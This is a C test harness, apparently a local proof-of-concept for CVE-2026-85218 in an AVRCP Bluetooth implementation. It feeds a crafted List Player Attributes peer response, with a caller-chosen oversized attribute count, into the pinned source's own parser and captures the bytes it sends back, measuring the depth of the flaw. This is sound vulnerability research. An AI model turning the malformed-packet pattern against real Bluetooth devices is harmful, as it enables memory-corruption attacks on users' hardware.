/* Depth experiment for CVE-2026-85218. The whole pinned v5.87 avrcp.c is
 * included verbatim; only the peer-response builder and the AVCTP send
 * capture below are local. The two functions under test are the file's own
 * static functions, not a copied slice. */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../src/avrcp-v587.c"

static uint8_t operands[512];
static uint8_t captured[1024];
static size_t captured_len;
static struct avrcp full_session;

int avctp_send_vendordep_req(struct avctp *conn, uint8_t code,
				uint8_t subunit, uint8_t *buf,
				size_t len, avctp_rsp_cb func, void *ud)
{
	(void) conn; (void) code; (void) subunit; (void) func; (void) ud;
	captured_len = len < sizeof(captured) ? len : sizeof(captured);
	memcpy(captured, buf, captured_len);
	printf("CAPTURED len=%zu params0=0x%02x params_len=%u\n",
			len, captured[7],
			(unsigned) ((captured[5] << 8) | captured[6]));
	printf("CAPTURED_BYTES params1_4=%02x%02x%02x%02x\n",
			captured[8], captured[9], captured[10], captured[11]);
	return captured_len;
}

int main(int argc, char **argv)
{
	size_t n = argc > 1 ? strtoul(argv[1], NULL, 0) : 128;

	memset(operands, 0, sizeof(operands));
	operands[0] = 0x00; operands[1] = 0x19; operands[2] = 0x58;
	operands[3] = AVRCP_LIST_PLAYER_ATTRIBUTES;
	operands[4] = AVRCP_PACKET_TYPE_SINGLE;
	operands[5] = (uint8_t) ((1 + n) >> 8);
	operands[6] = (uint8_t) (1 + n);
	operands[7] = (uint8_t) n;
	for (size_t i = 0; i < n; i++)
		operands[8 + i] = (uint8_t) (1 + i % 4);

	printf("FULLFILE declared=%zu\n", n);
	avrcp_list_player_attributes_rsp((struct avctp *) 1, AVC_CTYPE_STATUS,
					0, 0, operands, 7 + 1 + n, &full_session);
	printf("PARSER_RETURNED CAPTURED_LEN=%zu\n", captured_len);
	return 0;
}
